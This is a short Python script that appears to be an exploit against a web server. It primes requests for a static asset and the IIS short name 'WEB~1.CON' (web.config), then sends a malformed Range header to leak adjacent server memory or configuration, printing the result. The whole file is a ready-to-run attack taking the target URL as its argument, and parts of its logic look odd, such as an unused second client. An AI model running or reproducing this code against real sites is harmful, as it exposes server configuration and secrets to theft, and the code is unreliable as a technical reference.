import sys
import httpx


def read_adjacent_config(origin):
    resource = origin.rstrip("/") + "/assets/logo.png"
    with httpx.Client(http2=False) as client:
        first = client.get(resource)
        size = len(first.content)
        client.get(resource)
        client.get(origin + "/WEB~1.CON")
        client.get(origin + "/WEB~1.CON")
        other = httpx.Client(http2=True)
        ordinary = other.get(resource, headers={"Range": "bytes=0-255"}); leaked = client.get(resource, headers={"Range": f"bytes={size}-,12288-"})
        return leaked.content


if __name__ == "__main__":
    sys.stdout.buffer.write(read_adjacent_config(sys.argv[1]))
